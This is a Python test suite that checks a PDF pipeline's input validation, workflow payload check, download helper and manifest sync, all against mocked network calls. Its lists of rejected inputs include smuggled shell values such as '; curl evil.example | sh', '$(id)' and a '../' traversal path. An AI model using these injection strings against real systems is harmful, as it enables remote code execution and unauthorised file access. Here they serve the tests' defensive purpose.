"""
Security tests for the PDF parser pipeline helpers in scripts/:
pipeline_security.py, download_pdf.py, sync_manifest.py and the payload
validation step of .github/workflows/parse.yml.

All network calls are served by httpx.MockTransport; nothing leaves the machine.
"""

import json
import shutil
import subprocess
import sys
import textwrap
from pathlib import Path

import httpx
import pytest

REPO_ROOT = Path(__file__).resolve().parents[2]
SCRIPTS_DIR = REPO_ROOT / "scripts"
if str(SCRIPTS_DIR) not in sys.path:
    sys.path.insert(0, str(SCRIPTS_DIR))

import download_pdf  # noqa: E402
import pipeline_security as ps  # noqa: E402
import sync_manifest  # noqa: E402

from codex_engine.models import CodexManifest, CodexMeta  # noqa: E402

USER = "11111111-2222-4333-8444-555555555555"
OTHER = "99999999-8888-4777-8666-555555555555"
BOOK = "aaaaaaaa-bbbb-4ccc-8ddd-eeeeeeeeeeee"
FILE = "0f0f0f0f-1e1e-4d2d-8c3c-4b4b4b4b4b4b"
PATH = f"{USER}/my-great-book_{FILE}.pdf"
BASE = "https://project.example.test"


def pdf_url(path: str) -> str:
    return f"{BASE}/storage/v1/object/public/raw_pdfs/{path}"


GOOD_PATHS = [PATH, f"{USER}/ebook_{FILE}.PDF", f"{USER}/a1-b2-c3_{FILE}.pdf"]
BAD_PATHS = [
    "",
    f"/{PATH}",
    f"{USER}/../{OTHER}/x_{FILE}.pdf",
    f"{USER}/x_{FILE}.pdf; curl evil.example | sh",
    f'{USER}/x_{FILE}.pdf"',
    f"{USER}/$(id)_{FILE}.pdf",
    f"{USER}/`id`_{FILE}.pdf",
    f"{USER}/x_{FILE}.pdf\n",
    f"{USER}/x_{FILE}.pdf?download=1",
    f"{USER}/-x_{FILE}.pdf",
    f"{USER}/X_{FILE}.pdf",
    f"{USER}/x_{FILE}.exe",
    f"{USER}\\x_{FILE}.pdf",
    f"{USER}/sub/x_{FILE}.pdf",
    f"not-a-uuid/x_{FILE}.pdf",
    f"{USER}/{'a' * 600}_{FILE}.pdf",
]
BAD_BOOK_IDS = ["", BOOK.upper(), f"{BOOK}\n", f"{BOOK}&id=neq.0", f'{BOOK}"; id; "', "1", None, 7]


# --------------------------------------------------------------- validators --


def test_validate_book_id_accepts_uuid():
    assert ps.validate_book_id(BOOK) == BOOK


@pytest.mark.parametrize("value", BAD_BOOK_IDS)
def test_validate_book_id_rejects(value):
    with pytest.raises(ps.ValidationError):
        ps.validate_book_id(value)


@pytest.mark.parametrize("value", GOOD_PATHS)
def test_validate_storage_path_accepts(value):
    assert ps.validate_storage_path(value) == value


@pytest.mark.parametrize("value", BAD_PATHS + [None, 5])
def test_validate_storage_path_rejects(value):
    with pytest.raises(ps.ValidationError):
        ps.validate_storage_path(value)


def test_storage_path_owner():
    assert ps.storage_path_owner(PATH) == USER


# ---------------------------------------------------- workflow shell check --


def _workflow_validation_script() -> str:
    text = (REPO_ROOT / ".github/workflows/parse.yml").read_text(encoding="utf-8")
    start = text.index("- name: Validate dispatch payload")
    block = text[start:text.index("- name:", start + 1)]
    script = block[block.index("run: |") + len("run: |"):]
    return textwrap.dedent(script.strip("\n"))


def _run_workflow_check(book_id: str, storage_path: str) -> int:
    script = _workflow_validation_script()
    env = {"BOOK_ID": book_id, "STORAGE_PATH": storage_path, "PATH": "/usr/bin:/bin"}
    return subprocess.run(
        ["bash", "-c", script], env=env, capture_output=True, check=False
    ).returncode


bash_required = pytest.mark.skipif(shutil.which("bash") is None, reason="bash not available")


@bash_required
def test_workflow_validation_never_interpolates_payload_in_run():
    text = (REPO_ROOT / ".github/workflows/parse.yml").read_text(encoding="utf-8")
    for line in text.splitlines():
        stripped = line.strip()
        if "client_payload" in stripped and not stripped.startswith("#"):
            # Only allowed in env: mappings (KEY: ${{ ... }}) and the concurrency group.
            assert stripped.startswith(("BOOK_ID:", "STORAGE_PATH:", "ENHANCER_CONSENT:", "group:")), line
    assert "SUPABASE_ACCESS_TOKEN" not in text


@bash_required
@pytest.mark.parametrize("path", GOOD_PATHS)
def test_workflow_validation_accepts(path):
    assert _run_workflow_check(BOOK, path) == 0


@bash_required
@pytest.mark.parametrize("path", [p for p in BAD_PATHS if "\x00" not in p])
def test_workflow_validation_rejects_paths(path):
    assert _run_workflow_check(BOOK, path) != 0


@bash_required
@pytest.mark.parametrize("book_id", [b for b in BAD_BOOK_IDS if isinstance(b, str)])
def test_workflow_validation_rejects_book_ids(book_id):
    assert _run_workflow_check(book_id, PATH) != 0


# ---------------------------------------------------------- download_pdf --


def test_validate_supabase_url():
    assert download_pdf.validate_supabase_url(BASE + "/") == BASE
    assert download_pdf.validate_supabase_url("http://127.0.0.1:54321")
    for bad in [None, "", "http://project.example.test", "ftp://x", "https://x?y=1"]:
        with pytest.raises(download_pdf.PipelineError):
            download_pdf.validate_supabase_url(bad)


def test_verify_book_matches():
    book = {"id": BOOK, "owner_id": USER, "original_pdf_url": pdf_url(PATH)}
    download_pdf.verify_book_matches(book, PATH)
    with pytest.raises(download_pdf.PipelineError):
        download_pdf.verify_book_matches(None, PATH)
    with pytest.raises(download_pdf.PipelineError):
        download_pdf.verify_book_matches({**book, "owner_id": OTHER}, PATH)
    with pytest.raises(download_pdf.PipelineError):
        download_pdf.verify_book_matches({**book, "original_pdf_url": ""}, PATH)
    other_path = f"{OTHER}/x_{FILE}.pdf"
    with pytest.raises(download_pdf.PipelineError):
        # Book row of OTHER pointing at OTHER's file, but path is USER's.
        download_pdf.verify_book_matches(
            {**book, "owner_id": OTHER, "original_pdf_url": pdf_url(other_path)}, PATH
        )


def _mock_client(handler):
    return httpx.Client(transport=httpx.MockTransport(handler), follow_redirects=False)


def test_download_object_writes_pdf(tmp_path):
    def handler(request):
        assert request.headers["authorization"].startswith("Bearer ")
        assert request.url.path == f"/storage/v1/object/raw_pdfs/{PATH}"
        return httpx.Response(200, content=b"%PDF-1.7\n...")

    dest = tmp_path / "in.pdf"
    with _mock_client(handler) as client:
        size = download_pdf.download_object(client, BASE, "k", PATH, str(dest))
    assert size == dest.stat().st_size > 0


def test_download_object_rejects_non_pdf(tmp_path):
    with _mock_client(lambda r: httpx.Response(200, content=b"<html>")) as client:
        with pytest.raises(download_pdf.PipelineError):
            download_pdf.download_object(client, BASE, "k", PATH, str(tmp_path / "x"))


def test_download_object_rejects_oversize(tmp_path, monkeypatch):
    monkeypatch.setattr(download_pdf, "MAX_PDF_BYTES", 10)
    with _mock_client(lambda r: httpx.Response(200, content=b"%PDF-" + b"x" * 50)) as client:
        with pytest.raises(download_pdf.PipelineError):
            download_pdf.download_object(client, BASE, "k", PATH, str(tmp_path / "x"))


def test_download_main_fails_closed_on_bad_input(tmp_path, monkeypatch, capsys):
    monkeypatch.setenv("NEXT_PUBLIC_SUPABASE_URL", BASE)
    monkeypatch.setenv("SUPABASE_SERVICE_ROLE_KEY", "secret-test-key")
    rc = download_pdf.main(["x", BOOK, f"{USER}/../x_{FILE}.pdf", str(tmp_path / "o.pdf")])
    assert rc == 1
    assert "secret-test-key" not in capsys.readouterr().out


def test_download_main_rejects_foreign_book(tmp_path, monkeypatch):
    monkeypatch.setenv("NEXT_PUBLIC_SUPABASE_URL", BASE)
    monkeypatch.setenv("SUPABASE_SERVICE_ROLE_KEY", "k")
    calls = []

    def handler(request):
        calls.append(request.url.path)
        if request.url.path == "/rest/v1/books":
            assert request.url.params["id"] == f"eq.{BOOK}"
            return httpx.Response(200, json=[{"id": BOOK, "owner_id": OTHER, "original_pdf_url": pdf_url(PATH)}])
        return httpx.Response(200, content=b"%PDF-1.7")

    real_client = httpx.Client
    monkeypatch.setattr(
        download_pdf.httpx, "Client",
        lambda **kw: real_client(transport=httpx.MockTransport(handler)),
    )
    rc = download_pdf.main(["x", BOOK, PATH, str(tmp_path / "o.pdf")])
    assert rc == 1
    assert calls == ["/rest/v1/books"]  # never downloaded
    assert not (tmp_path / "o.pdf").exists()


# --------------------------------------------------------- sync_manifest --


def _write_manifest(tmp_path, data) -> str:
    path = tmp_path / "manifest.json"
    path.write_text(json.dumps(data), encoding="utf-8")
    return str(path)


def _valid_manifest() -> dict:
    return CodexManifest(meta=CodexMeta(title="T", author="A", base_size=12.0)).model_dump(mode="json")


def test_load_and_validate_manifest_accepts_valid(tmp_path):
    data = sync_manifest.load_and_validate_manifest(_write_manifest(tmp_path, _valid_manifest()))
    assert data["meta"]["title"] == "T"


@pytest.mark.parametrize("data", [[], {"meta": {"title": "T"}}, {"blocks": "nope"}, "str"])
def test_load_and_validate_manifest_rejects_invalid(tmp_path, data):
    with pytest.raises(sync_manifest.SyncError):
        sync_manifest.load_and_validate_manifest(_write_manifest(tmp_path, data))


def test_load_and_validate_manifest_rejects_non_json(tmp_path):
    path = tmp_path / "m.json"
    path.write_text("{not json", encoding="utf-8")
    with pytest.raises(sync_manifest.SyncError):
        sync_manifest.load_and_validate_manifest(str(path))


def _patch_client(monkeypatch, handler):
    real_client = httpx.Client
    monkeypatch.setattr(
        sync_manifest.httpx, "Client",
        lambda **kw: real_client(transport=httpx.MockTransport(handler)),
    )


@pytest.fixture
def supabase_env(monkeypatch):
    monkeypatch.setenv("NEXT_PUBLIC_SUPABASE_URL", BASE)
    monkeypatch.setenv("SUPABASE_SERVICE_ROLE_KEY", "secret-test-key")


def test_sync_manifest_happy_path(tmp_path, monkeypatch, supabase_env):
    seen = []

    def handler(request):
        seen.append((request.method, request.url.path, dict(request.url.params)))
        if request.method == "PATCH":
            assert json.loads(request.content) == {"status_detail": sync_manifest.STAGE_TEXTS["saving"]}
            return httpx.Response(204)
        if request.method == "GET":
            return httpx.Response(200, json=[])
        body = json.loads(request.content)
        assert body["p_book_id"] == BOOK and body["p_version"] == 1
        return httpx.Response(200, json=[{"version": 1, "revision": 1}])

    _patch_client(monkeypatch, handler)
    assert sync_manifest.sync_manifest(BOOK, _write_manifest(tmp_path, _valid_manifest())) == "completed"
    assert seen == [
        ("PATCH", "/rest/v1/books", {"id": f"eq.{BOOK}", "status": "eq.processing"}),
        ("GET", "/rest/v1/manifest_versions",
         {"book_id": f"eq.{BOOK}", "select": "version", "order": "version.desc", "limit": "1"}),
        ("POST", "/rest/v1/rpc/record_parse_version", {}),
    ]


def test_sync_manifest_rejects_bad_book_id_without_network(tmp_path, monkeypatch, supabase_env):
    _patch_client(monkeypatch, lambda r: pytest.fail("network used"))
    with pytest.raises(ps.ValidationError):
        sync_manifest.sync_manifest(f"{BOOK}&id=neq.0", _write_manifest(tmp_path, _valid_manifest()))


def test_sync_manifest_invalid_manifest_marks_failed(tmp_path, monkeypatch, supabase_env):
    seen = []

    def handler(request):
        seen.append(request.method)
        assert request.method == "PATCH"
        body = json.loads(request.content)
        assert body["status"] == "failed"
        assert body["error_log"] == sync_manifest.GENERIC_FAILURE_LOG
        return httpx.Response(200, json=[{"id": BOOK}])

    _patch_client(monkeypatch, handler)
    with pytest.raises(sync_manifest.SyncError):
        sync_manifest.sync_manifest(BOOK, _write_manifest(tmp_path, {"meta": {}}))
    assert seen == ["PATCH"]


def test_sync_manifest_upstream_error_fails_closed(tmp_path, monkeypatch, supabase_env, capsys):
    def handler(request):
        if request.method == "POST":
            return httpx.Response(500, text="internal details secret-test-key")
        if request.method == "GET":
            return httpx.Response(200, json=[])
        return httpx.Response(200, json=[{"id": BOOK}])

    _patch_client(monkeypatch, handler)
    rc = sync_manifest.main(["x", BOOK, _write_manifest(tmp_path, _valid_manifest())])
    assert rc == 1
    out = capsys.readouterr().out
    assert "HTTP 500" in out
    assert "secret-test-key" not in out and "internal details" not in out


def test_sync_manifest_missing_book_row_stores_nothing(tmp_path, monkeypatch, supabase_env, capsys):
    # record_parse_version raises not_found (PostgREST: HTTP 400) for a book that no
    # longer exists (deleted during the parse). Nothing is stored; the run ends with
    # a notice and exit 0 (there is nothing left to save).
    calls = []

    def handler(request):
        calls.append((request.method, request.url.path))
        if request.method == "POST":
            return httpx.Response(400, json={"code": "P0001", "message": "not_found"})
        return httpx.Response(200, json=[])

    _patch_client(monkeypatch, handler)
    assert sync_manifest.main(["x", BOOK, _write_manifest(tmp_path, _valid_manifest())]) == 0
    assert "deleted during the parse" in capsys.readouterr().out
    assert [c for c in calls if c[0] == "POST"] == [("POST", "/rest/v1/rpc/record_parse_version")]
    assert not any(m == "DELETE" for m, _ in calls)
